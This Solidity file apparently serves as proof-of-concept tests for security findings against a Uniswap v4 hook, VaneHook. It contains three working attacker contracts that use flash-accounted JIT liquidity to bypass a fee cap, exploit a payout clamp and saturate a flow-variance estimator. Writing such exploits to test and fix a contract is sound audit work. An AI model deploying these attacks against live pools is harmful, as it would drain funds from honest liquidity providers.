// SPDX-License-Identifier: MIT
pragma solidity 0.8.26;

import {IPoolManager} from "v4-core/interfaces/IPoolManager.sol";
import {IUnlockCallback} from "v4-core/interfaces/callback/IUnlockCallback.sol";
import {PoolKey} from "v4-core/types/PoolKey.sol";
import {PoolId, PoolIdLibrary} from "v4-core/types/PoolId.sol";
import {SwapParams, ModifyLiquidityParams} from "v4-core/types/PoolOperation.sol";
import {BalanceDelta} from "v4-core/types/BalanceDelta.sol";
import {Currency} from "v4-core/types/Currency.sol";
import {TickMath} from "v4-core/libraries/TickMath.sol";
import {FullMath} from "v4-core/libraries/FullMath.sol";
import {FixedPoint96} from "v4-core/libraries/FixedPoint96.sol";
import {StateLibrary} from "v4-core/libraries/StateLibrary.sol";
import {TransientStateLibrary} from "v4-core/libraries/TransientStateLibrary.sol";
import {CurrencySettler} from "v4-core-test/utils/CurrencySettler.sol";

import {VaneHook} from "../../src/VaneHook.sol";

/// Shared plumbing for attackers that run everything inside ONE PoolManager unlock, so all
/// capital is flash-accounted: only the net P&L is ever settled in real tokens.
abstract contract FlashBase is IUnlockCallback {
    using PoolIdLibrary for PoolKey;
    using StateLibrary for IPoolManager;
    using TransientStateLibrary for IPoolManager;
    using CurrencySettler for Currency;

    IPoolManager public immutable manager;
    VaneHook public immutable hook;
    PoolKey internal key;

    int256 internal constant HUGE = 1e36;

    constructor(IPoolManager m, VaneHook h) {
        manager = m;
        hook = h;
    }

    function _swap(bool zeroForOne, int256 amountSpecified, uint160 limit) internal returns (BalanceDelta d) {
        (uint160 now_,,,) = manager.getSlot0(key.toId());
        if (zeroForOne ? now_ <= limit : now_ >= limit) return d;
        d = manager.swap(
            key, SwapParams({zeroForOne: zeroForOne, amountSpecified: amountSpecified, sqrtPriceLimitX96: limit}), ""
        );
    }

    function _accum() internal view returns (int64) {
        return hook.poolStateAux(key.toId()).flowAccum;
    }

    function _unit() internal view returns (uint256) {
        return uint256(hook.flowUnitOf(key.toId()));
    }

    /// Exact-input sell (paid in currency1, no conversion) that brings the flow accumulator
    /// down to exactly `target`, by stopping at the price where the active liquidity has
    /// released exactly that much currency1.
    function _sellAccumTo(int64 target) internal {
        int64 a = _accum();
        if (a <= target) return;
        uint256 y = uint256(int256(a) - int256(target)) * _unit();
        (uint160 sqrtA,,,) = manager.getSlot0(key.toId());
        uint128 L = manager.getLiquidity(key.toId());
        require(L != 0, "sell: price left the JIT range");
        uint256 step = FullMath.mulDivRoundingUp(y, FixedPoint96.Q96, L);
        _swap(true, -HUGE, uint160(uint256(sqrtA) - step));
    }

    /// Exact-input buy (hook collects in currency0) that brings the accumulator UP to `target`
    /// inside the active liquidity, stopping where exactly that much currency1 has gone in.
    function _buyAccumTo(int64 target) internal {
        int64 a = _accum();
        if (a >= target) return;
        uint256 y = uint256(int256(target) - int256(a)) * _unit();
        (uint160 sqrtA,,,) = manager.getSlot0(key.toId());
        uint128 L = manager.getLiquidity(key.toId());
        require(L != 0, "buy: price left the JIT range");
        uint256 step = FullMath.mulDivRoundingUp(y, FixedPoint96.Q96, L);
        _swap(false, -HUGE, uint160(uint256(sqrtA) + step));
    }

    function _settleAll() internal {
        _settle(key.currency0);
        _settle(key.currency1);
    }

    function _settle(Currency c) internal {
        int256 d = manager.currencyDelta(address(this), c);
        if (d < 0) c.settle(manager, address(this), uint256(-d), false);
        else if (d > 0) c.take(manager, address(this), uint256(d), false);
    }
}

/// [FL-1] Buys the whole priced walk at the capped price, then sells it back at full price.
///
/// `_capTake` credits a capped currency0 collection with the share of its walk it paid for,
/// but applies that share to the RAW accumulator move. The walk itself is priced on the
/// accumulator clamped to +-2^32 (`_priced`). A buy whose raw flow is many times the bound,
/// poured into the attacker's own JIT liquidity at a far price, is capped (its currency0 leg
/// is tiny), yet the credited share of its raw flow still exceeds the bound: the belief has
/// moved by the FULL priced walk for a fraction of its price.
contract CapBypassAttacker is FlashBase {
    struct Plan {
        int24 jitLo;
        int24 jitHi;
        uint128 jitL;
        uint256 buyR; // currency1 poured into the JIT range by each capped buy
        uint256 cycles;
        uint160 startSqrt;
        bool bypass; // false: the same transaction with no capped buys at all (baseline)
        int24 lowWidth; // width of the currency1-only JIT range below the landing price
    }

    Plan internal plan;

    // Diagnostics of the last cycle.
    int64 public creditedAfterCappedBuy;
    uint256 public cyclesRun;

    constructor(IPoolManager m, VaneHook h) FlashBase(m, h) {}

    function run(PoolKey memory k, Plan memory p) external {
        key = k;
        plan = p;
        manager.unlock("");
    }

    function unlockCallback(bytes calldata) external returns (bytes memory) {
        require(msg.sender == address(manager), "pm");
        Plan memory p = plan;

        // A. JIT liquidity far above the price, all currency0, flash-accounted.
        manager.modifyLiquidity(key, ModifyLiquidityParams(p.jitLo, p.jitHi, int256(uint256(p.jitL)), 0), "");

        // B. Cross the honest band and the empty ticks up to the JIT range. The walk this
        //    buys is priced in full (its currency0 leg, from honest liquidity, keeps it below
        //    the cap); the first cycle's sell walks it back, paid, so it is a wash minus the
        //    haircut. Remember how much currency1 it put in: the closing sell takes it out.
        _swap(false, -HUGE, TickMath.getSqrtPriceAtTick(p.jitLo));
        int64 crossed = _accum();

        // A second JIT position just below the landing price, at the same liquidity, so the
        // range is continuous across it. Added now, with the price above it, it holds only
        // currency1: the sells that walk the accumulator back draw on it.
        if (p.bypass) {
            manager.modifyLiquidity(
                key, ModifyLiquidityParams(p.jitLo - p.lowWidth, p.jitLo, int256(uint256(p.jitL)), 0), ""
            );
        }

        if (!p.bypass) {
            manager.modifyLiquidity(key, ModifyLiquidityParams(p.jitLo, p.jitHi, -int256(uint256(p.jitL)), 0), "");
            _swap(true, -HUGE, p.startSqrt);
            _settleAll();
            return "";
        }

        // D. The loop. Each capped buy moves the belief across the whole priced band for the
        //    capped price; each sell walks it back for the full price.
        for (uint256 i = 0; i < p.cycles; i++) {
            _swap(false, -int256(p.buyR), TickMath.getSqrtPriceAtTick(p.jitHi));
            creditedAfterCappedBuy = _accum();
            _sellAccumTo(0);
        }
        cyclesRun = p.cycles;

        // E. Leave the accumulator where the closing sell will bring it back to zero, with
        //    one more capped buy, so the close walks a positive belief down (paid) rather
        //    than building a negative one.
        if (crossed > 0) {
            _swap(false, -int256(p.buyR), TickMath.getSqrtPriceAtTick(p.jitHi));
            _sellAccumTo(crossed);
        }

        // F. Pull the JIT liquidity (principal plus every fee it earned).
        manager.modifyLiquidity(key, ModifyLiquidityParams(p.jitLo, p.jitHi, -int256(uint256(p.jitL)), 0), "");
        manager.modifyLiquidity(
            key, ModifyLiquidityParams(p.jitLo - p.lowWidth, p.jitLo, -int256(uint256(p.jitL)), 0), ""
        );

        // G. Close at the starting price, so no inventory is left to value.
        _swap(true, -HUGE, p.startSqrt);

        _settleAll();
        return "";
    }
}

/// [FL-2] Walks a belief back with swaps that each CROSS zero belief, sized so the walk
/// average lands exactly on the pool fee. `_clampPayout` clamps the average, so it never
/// binds, and each leg is paid the full potential drop G(a) - G(b). Repeated, that pays the
/// unclamped potential of the whole belief instead of the fee-clamped integral.
contract ZigzagAttacker is FlashBase {
    using PoolIdLibrary for PoolKey;
    using StateLibrary for IPoolManager;

    struct Plan {
        int24 jitLo;
        int24 jitHi;
        uint128 jitL;
        uint256 legs;
        bool zigzag; // false: plain small-step walk-back, for comparison
        uint160 startSqrt;
        uint256 steps; // plain mode: number of equal sell legs
    }

    Plan internal plan;

    constructor(IPoolManager m, VaneHook h) FlashBase(m, h) {}

    function run(PoolKey memory k, Plan memory p) external {
        key = k;
        plan = p;
        manager.unlock("");
    }

    /// Unclamped belief at a given accumulator value, as the hook computes it (X64).
    function _x(int64 accum) internal view returns (int256) {
        PoolId id = key.toId();
        int256 kappa = int256(uint256(hook.kappaOf(id)));
        int256 a = int256(accum);
        int256 B = int256(1) << 32;
        if (a > B) a = B;
        if (a < -B) a = -B;
        return int256(hook.beliefOf(id)) + kappa * a;
    }

    function unlockCallback(bytes calldata) external returns (bytes memory) {
        require(msg.sender == address(manager), "pm");
        Plan memory p = plan;
        PoolId id = key.toId();

        // A dust swap, below one flow unit, so the block rolls over (the stored belief is
        // committed and decayed) before it is read. It walks nothing and pays nothing.
        _swap(true, -1e6, TickMath.MIN_SQRT_PRICE + 1);

        // JIT liquidity around the price: recaptures the LP fee on the large gross notional
        // the zigzag trades, and keeps every leg near the opening price.
        manager.modifyLiquidity(key, ModifyLiquidityParams(p.jitLo, p.jitHi, int256(uint256(p.jitL)), 0), "");

        int256 kappa = int256(uint256(hook.kappaOf(id)));
        int256 fee = (int256(uint256(key.fee)) << 64) / 1_000_000;
        int256 delta0 = int256(hook.beliefOf(id));

        if (p.zigzag) {
            // Leg i walks from belief a to -(a - 2*fee) (or back), whose average is exactly
            // `fee` (inside the band, G(x) = x^2/2), so the clamp never binds.
            for (uint256 i = 0; i < p.legs; i++) {
                int256 x = _x(_accum());
                int256 mag = x < 0 ? -x : x;
                if (mag <= 2 * fee) break;
                int256 targetX = x > 0 ? -(mag - 2 * fee) : (mag - 2 * fee);
                // x = delta0 + kappa * accum  =>  accum = (x - delta0) / kappa
                int64 targetAccum = int64((targetX - delta0) / kappa);
                if (x > 0) _sellAccumTo(targetAccum);
                else _buyAccumTo(targetAccum);
            }
        }
        // Finish (or, in plain mode, do all of it) in equal small steps back to zero belief.
        {
            int256 x = _x(_accum());
            int64 zeroAccum = int64((0 - delta0) / kappa);
            uint256 n = p.steps == 0 ? 1 : p.steps;
            int64 a0 = _accum();
            for (uint256 i = 1; i <= n; i++) {
                int64 t = int64(int256(a0) + ((int256(zeroAccum) - int256(a0)) * int256(i)) / int256(n));
                if (x > 0) _sellAccumTo(t);
                else _buyAccumTo(t);
            }
        }

        manager.modifyLiquidity(key, ModifyLiquidityParams(p.jitLo, p.jitHi, -int256(uint256(p.jitL)), 0), "");
        // Restore the starting price (through the honest liquidity only).
        (uint160 now_,,,) = manager.getSlot0(id);
        if (now_ > p.startSqrt) _swap(true, -HUGE, p.startSqrt);
        else if (now_ < p.startSqrt) _swap(false, -HUGE, p.startSqrt);

        _settleAll();
        return "";
    }
}

/// [FL-4] Saturates the flow-variance estimator for the price of the hook's take on one
/// priced band, instead of the honest LPs' fee on a 43,000-ether round trip. The saturating
/// flow is traded against the attacker's own JIT liquidity inside one unlock, so the swap and
/// the position cancel and only the honest LPs' share of the fee is paid.
contract SaturationAttacker is FlashBase {
    int24 internal lo;
    int24 internal hi;
    uint128 internal jitL;
    int64 internal targetAccum;

    constructor(IPoolManager m, VaneHook h) FlashBase(m, h) {}

    function run(PoolKey memory k, int24 lo_, int24 hi_, uint128 jitL_, int64 target_) external {
        key = k;
        lo = lo_;
        hi = hi_;
        jitL = jitL_;
        targetAccum = target_;
        manager.unlock("");
    }

    function unlockCallback(bytes calldata) external returns (bytes memory) {
        require(msg.sender == address(manager), "pm");
        // Dust first (below one flow unit: walks and pays nothing) so the block rolls over, and
        // the accumulator read below is this block's. A sell, so that a checkpoint falling due
        // is not deferred: the committed belief is negative after the previous block's sell.
        _swap(true, -1e6, TickMath.MIN_SQRT_PRICE + 1);
        manager.modifyLiquidity(key, ModifyLiquidityParams(lo, hi, int256(uint256(jitL)), 0), "");
        _sellAccumTo(targetAccum);
        manager.modifyLiquidity(key, ModifyLiquidityParams(lo, hi, -int256(uint256(jitL)), 0), "");
        _settleAll();
        return "";
    }
}
